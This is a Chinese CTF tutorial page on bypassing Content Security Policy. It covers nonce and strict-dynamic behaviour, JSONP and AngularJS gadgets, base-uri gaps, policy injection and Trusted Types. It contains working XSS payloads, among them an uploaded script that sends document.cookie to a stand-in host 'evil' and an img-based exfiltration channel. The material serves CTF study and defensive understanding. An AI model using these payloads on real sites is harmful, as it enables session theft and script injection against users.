---
title: CTF Web - CSP 深度绕过
categories: ["web"]
topics:
  - CSP
  - strict-dynamic
  - nonce
  - JSONP
  - Trusted Types
  - script gadget
signals:
  - content-security-policy
  - script-src
  - nonce
  - strict-dynamic
  - base-uri
  - 内联脚本被拒
  - trusted-types
load_when: 响应头出现 Content-Security-Policy、注入 HTML 后脚本不执行、题目给 nonce 或 report-uri 时。
---
# CTF Web — CSP 深度绕过

> **适用版本**: CSP Level 2/3, Chrome 130, Firefox 133, Safari 18, AngularJS 1.8.x, DOMPurify 3.1.x
> **最后更新**: 2026-12-04
> **覆盖**: 指令语义与回退链, nonce/strict-dynamic, base-uri 与 object-src 缺口, JSONP 与 Angular gadget, 策略注入, Trusted Types
> **参考**: PortSwigger CSP, W3C CSP3 规范, Google CSP Evaluator, MDN script-src

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

CSP 题的判定标准只有一条：注入的标签确实进了 HTML，但脚本没执行。先排除转义、sanitizer 与 WAF，再确认是 CSP 拦的。

### 第一信号

- 响应头带 `Content-Security-Policy`，且 `script-src` 不含 `'unsafe-inline'`。
- 注入 `<script>alert(1)</script>` 后页面无反应，Console 出现 `Refused to execute inline script`。
- 页面 HTML 里带 `nonce-xxxx`，刷新后值变化。
- 头里出现 `'strict-dynamic'`、`trusted-types`、`require-trusted-types-for`。
- 存在 `report-uri` / `report-to`，且参数值被反射进头（策略注入前提）。
- 题目有上传、有 `callback=` 参数、或允许引 `ajax.googleapis.com`。

### 5 分钟检查清单

```bash
# 1. 完整取头，别只看 default-src
curl -sI 'http://t/' | tr -d '\r' | grep -i -E 'content-security-policy|report'

# 2. nonce 是否每次变化、是否被反射
curl -s 'http://t/' | grep -o "nonce-[A-Za-z0-9+/=]*" | head -3
curl -s 'http://t/?q=NONCETEST' | grep -o 'nonce=[^ >]*' | head -3

# 3. 区分「被 CSP 拦」与「被转义」
curl -s 'http://t/?q=<script>alert(1)</script>' | grep -c 'alert(1)'

# 4. 列同源可加载资源：上传目录、JSONP、静态目录
curl -s 'http://t/' | grep -o -E 'src="[^"]+"' | sort -u

# 5. 有上传先传个 .js，试 script-src 'self'
printf 'alert(document.domain)' > p.js && curl -s -F 'f=@p.js' 'http://t/upload'
```

### 现象 → 推断

| 现象 | 推断 |
| --- | --- |
| 内联被拒，同源外链可执行 | 缺 `'unsafe-inline'`，走上传或同源 JSONP |
| 外链也被拒，控制台报 host 不匹配 | 白名单严格，找白名单域内的 JSONP |
| 带 nonce 的能跑，注入的不能 | nonce 不可预测，找反射点或 gadget |
| 头里有 `'strict-dynamic'` | 白名单与 `'self'` 被忽略，只需一个可信脚本再 DOM 注入 |
| 注入 `<base>` 后相对脚本 404 | 缺 `base-uri`，相对 URL 解析被改 |
| 头里回显了我的参数 | 策略注入，用 `;` 追加 `script-src-elem` |

---

## 核心知识点

### script-src 语义与回退链

典型响应头原文：

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

回退链（CSP3）：元素级 `script-src-elem` → `script-src` → `default-src`；事件属性与 `javascript:` URL 用 `script-src-attr` → `script-src` → `default-src`。`'self'` 按 origin（scheme+host+port）匹配，先重定向到别域则最终 URL 不匹配（需实测浏览器差异）。多个 CSP 头同时存在取交集：任一头不通过就拦。

### nonce、hash 与 strict-dynamic

- `'unsafe-inline'` 与 nonce/hash 同时出现时，支持 CSP2 的浏览器忽略 `'unsafe-inline'`；这是「以为放开了其实没有」的常见误判。
- `nonce` 必须每响应随机（≥128 bit），可预测或可复用即等于没有。
- `'strict-dynamic'`（Chrome 52+、Firefox 52+、Safari 15.4+，后者需实测）：忽略 host 白名单与 `'self'`，只放行带 nonce/hash 的脚本及其通过 `document.createElement('script')` 派生出的脚本。
- `'unsafe-eval'` 管 `eval`/`Function`/`setTimeout(字符串)`；`'wasm-unsafe-eval'` 管 WebAssembly。缺 `'unsafe-eval'` 时，走 `Function` 构造的 gadget 会失败。

### base-uri、object-src 与策略缺口

- `default-src` 不覆盖 `base-uri`、`form-action`、`frame-ancestors`、`sandbox`。漏写 `base-uri` 即可注入 `<base href="//evil/">` 改变全部相对 URL。
- 脚本劫持能否成立取决于 `script-src`：`script-src 'self'` 时 base 指向外域会被拦，此时 `base-uri` 的价值在于改相对表单 action 与相对链接（需实测）。
- `object-src` 未显式声明时回退到 `default-src`；写成 `object-src 'none'` 才是真正关闭插件路径。
- `img-src` 常被放开，`<img src=//evil/?c=...>` 是默认外带通道。

### JSONP、Angular 与脚本 gadget

- JSONP：白名单域上的 `?callback=` 端点直接执行任意函数名，`<script src="https://allowed/x?callback=alert(1)//">`。
- Google 历史端点 `https://accounts.google.com/o/oauth2/revoke?callback=alert(1)` 已被收紧，现代环境中多数要求合法 token（需实测）。
- AngularJS 1.x 于 2022-01 EOL，`ajax.googleapis.com` 上的旧版仍可作 gadget，表达式内用 `constructor.from` 触发回调可避开 `eval`：

```html
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js"></script>
<div ng-app ng-csp><input autofocus ng-focus=$event.path|orderBy:'[].constructor.from([1],alert)'></div>
```

- 净化器与 CSP 组合时注意 CVE：CVE-2024-45801（DOMPurify <2.5.4 与 <3.1.3，嵌套深度检查可绕，CVSS 7.0，CWE-1321，修复版 2.5.4/3.1.3）。

### 报告端点、策略注入与 Trusted Types

- `report-uri`/`report-to` 会把 `blocked-uri`、`document-uri`、`violated-directive` 发到收集端；收集端可读时，等于拿到被拦 URL 与页面路径。
- 策略注入：参数被拼进头时插入 `;`，再接 `script-src-elem 'unsafe-inline'`——`script-src-elem` 可覆盖已有 `script-src` 对 `<script>` 元素的限制（PortSwigger 研究结论）。
- Trusted Types：`require-trusted-types-for 'script'` 让 `innerHTML`、`script.src`、`eval` 只接受 `TrustedHTML`/`TrustedScript`。Chrome 83+ 支持，Firefox 与 Safari 未实现（需实测）。
- TT 绕过方向：未纳入强制的 sink（`srcdoc`、部分 `setAttribute`）、DOM clobbering 覆盖策略名、polyfill 缺陷（仅推测）。

---

## 攻击链与解题流程

### Step 1：取全策略并判定类型

前提：能读到响应头。失败分支：头被 CDN 改写时用 `curl --compressed` 或指定 `Accept-Encoding: identity` 重取。

```bash
curl -s -D - -o /dev/null 'http://t/' | tr -d '\r' | grep -i content-security-policy | fold -w 120
```

### Step 2：确认注入点真的进了 HTML

前提：有回显位。失败分支：被 HTML 实体转义时改测属性上下文 `"><b x=`，或换 `svg`/`math` 上下文。

```bash
curl -s 'http://t/?q=<b id=p>X</b>' | grep -o '<b id=p>X</b>'
```

### Step 3：`'self'` + 上传 → 同源脚本

前提：允许上传且扩展名/Content-Type 不校验。失败分支：只收图片时试 `.jpg` 内容嗅探、`?x=.js` 路径后缀、或 `Content-Disposition` 缺失导致浏览器按 MIME 嗅探（需实测 `X-Content-Type-Options`）。

```bash
printf 'location="//evil/?"+document.cookie' > p.js
curl -s -F 'f=@p.js;filename=p.js' 'http://t/upload'
curl -s 'http://t/uploads/p.js' | head -c 60
```

### Step 4：白名单域 → JSONP 或开放重定向

前提：`script-src` 里有第三方域。失败分支：端点已收紧或返回 `application/json` 时，去 `crt.sh` 与子域枚举里找同域其它 JSONP；重定向在现代浏览器不改变 host 校验，通常无效（需实测）。

```bash
curl -s 'https://allowed.example/jp?callback=alert(1)' | head -c 200
curl -sI 'https://allowed.example/redir?u=https://evil.example/x.js' | grep -i location
```

### Step 5：`'strict-dynamic'` → 找可用的脚本 gadget

前提：页面已有带 nonce 的脚本，且存在把字符串交给 DOM API 的代码。失败分支：无 gadget 时退回 DOM clobbering 或原型污染改配置。

```bash
# 在页面里找能落地的 sink 与已注册的全局对象
curl -s 'http://t/' | grep -o -E '(innerHTML|insertAdjacentHTML|document\.write|eval\(|new Function)' | sort | uniq -c
```

### Step 6：策略注入或 Trusted Types 兜底

前提：参数被拼进 CSP 头，或站点开了 TT 但存在未强制 sink。失败分支：头被 `add_header` 覆盖时，改为在 `report-to` 组名处注入。

```bash
curl -sI 'http://t/?r=;script-src-elem%20%27unsafe-inline%27' | grep -i content-security-policy
```

---

## 常见变体与绕过

| 场景 | 手法 |
| --- | --- |
| 只给 nonce，无 `'unsafe-inline'` | 找 nonce 反射点，或复用页面已有 nonce 的 `<script>` 注入点 |
| `script-src 'self'` | 上传 `.js`、同源 JSONP、`/api/..%2f` 路径穿越到静态目录 |
| 白名单 CDN | 该 CDN 上的 Angular/Vue/jQuery 旧版 gadget，`callback=` 类端点 |
| `base-uri` 缺失 | `<base href="//evil/">` 改相对 URL；配合相对 form action 劫持 |
| `object-src` 缺失 | 老浏览器 `<object>`/`<embed>` 加载插件（大多已失效，需实测） |
| `script-src-attr 'none'` 缺失 | 内联事件仍可执行：`<img src=x onerror=...>` |
| 严格策略 + 无外带通道 | DOM-based dangling markup，诱导点击把 token 带出 |
| 只拦 `script-src` | `<meta http-equiv=refresh>`、`<link rel=prefetch>` 做旁路信息收集 |

补充：`sandbox` 指令会禁用脚本与表单，`allow-scripts allow-same-origin` 组合可逃逸；`frame-ancestors` 与 `X-Frame-Options` 同时存在时取更严者。

---

## 工具与脚本模板

### 策略抓取与打分

```bash
#!/usr/bin/env bash
# 抓全部 CSP 头并做粗打分：命中越多说明越松
u="${1:?usage: $0 <url>}"
curl -s -D - -o /dev/null "$u" | tr -d '\r' \
  | grep -i '^content-security-policy' \
  | tee /tmp/csp.txt
grep -qi "unsafe-inline" /tmp/csp.txt && echo "[+] unsafe-inline 存在"
grep -qi "unsafe-eval"   /tmp/csp.txt && echo "[+] unsafe-eval 存在"
grep -qi "strict-dynamic" /tmp/csp.txt && echo "[!] strict-dynamic：转向 gadget"
grep -qi "base-uri"      /tmp/csp.txt || echo "[+] 缺 base-uri"
grep -qi "object-src"    /tmp/csp.txt || echo "[+] 缺 object-src"
grep -qi "report-uri\|report-to" /tmp/csp.txt && echo "[!] 有报告端点，试策略注入"
```

### 白名单域 JSONP 探测

```bash
#!/usr/bin/env bash
# 对 script-src 里出现的每个域名试常见 JSONP 路径
csp=$(curl -s -D - -o /dev/null 'http://t/' | tr -d '\r' | grep -i '^content-security-policy')
hosts=$(echo "$csp" | grep -oE 'https?://[a-z0-9.-]+' | sort -u)
for h in $hosts; do
  for p in "/jp?callback=cb" "/api/jsonp?callback=cb" "/jsonp?cb=cb" "/?callback=cb"; do
    code=$(curl -s -o /tmp/o -w '%{http_code}' "$h$p")
    grep -q 'cb(' /tmp/o && echo "[+] $h$p -> $code"
  done
done
```

### Python：批量候选脚本源可执行性判定

```python
import re, sys, requests

base = sys.argv[1]
cands = [c.strip() for c in sys.argv[2:]]
r = requests.get(base, timeout=10)
csp = " ".join(v for k, v in r.headers.items() if k.lower() == "content-security-policy")
print("CSP:", csp or "<none>")
for c in cands:
    rr = requests.get(c, timeout=10)
    ct = rr.headers.get("content-type", "")
    print(f"{rr.status_code} {ct:32s} {len(rr.content):6d} {c}")
```

---

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 加了 `'unsafe-inline'` 仍被拦 | 同时存在 nonce/hash，`'unsafe-inline'` 被忽略 | 去掉 nonce 再测；对比头原文 |
| 注入脚本不执行但页面无报错 | `script-src` 未拦，被 sanitizer 删了 | `curl` 看原始 HTML 里标签是否还在 |
| `strict-dynamic` 下外链白名单失效 | 规范要求忽略 host 白名单 | 改用 nonce 脚本派生，或找 gadget |
| `<base>` 注入后脚本仍 404 | `script-src 'self'` 拦了外域最终 URL | 看 Console 报的 target URL |
| JSONP 端点返回 JSON | 端点已收紧或需鉴权 | `curl` 看 `content-type` 与首字节 |
| 上传的 js 加载后报 MIME 错 | `X-Content-Type-Options: nosniff` | `curl -I` 看该头是否存在 |
| 策略注入无效 | 头被网关覆盖，或分号被编码 | 用 `%3B` 试，或注入到最后一条指令后 |
| 外带无响应 | `img-src`/`connect-src` 全关 | 看 Console 的 CSP 违规类型 |

---

## 进阶方向

- CSP Evaluator（`csp-evaluator.withgoogle.com`）给出策略等级与已知 bypass 提示，先跑一遍再看手测方向。
- 报告端点当信道：`report-to` 组名可控时可注入自定义 endpoint，把违规内容外带。
- Trusted Types 与 sanitizer 组合：TT 只保证「字符串来自策略」，策略本身有洞仍可 XSS。
- 与 mXSS 组合：CSP 放行 `'self'` 而前端用 DOMPurify 时，mXSS 是更短的路径（见 `knowledge/web-mxss-sanitizer-bypass.md`）。
- 与 cache deception 组合：`script-src 'self'` 下用缓存投毒把 attacker JS 放到同源路径。

---

## 参考来源

- [PortSwigger — Content security policy](https://portswigger.net/web-security/cross-site-scripting/content-security-policy)（访问于 2026-12-04）
- [W3C — Content Security Policy Level 3](https://www.w3.org/TR/CSP3/)（访问于 2026-12-04）
- [MDN — CSP script-src](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/script-src)（访问于 2026-12-04）
- [MDN — CSP trusted-types](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/trusted-types)（访问于 2026-12-04）
- [MDN — CSP base-uri](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/base-uri)（访问于 2026-12-04）
- [Google — Strict CSP](https://csp.withgoogle.com/docs/strict-csp.html)（访问于 2026-12-04）
- [Google — CSP Evaluator](https://csp-evaluator.withgoogle.com/)（访问于 2026-12-04）
- [PortSwigger Research — Bypassing CSP with policy injection](https://portswigger.net/research/bypassing-csp-with-policy-injection)（访问于 2026-12-04）
- [OWASP — Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)（访问于 2026-12-04）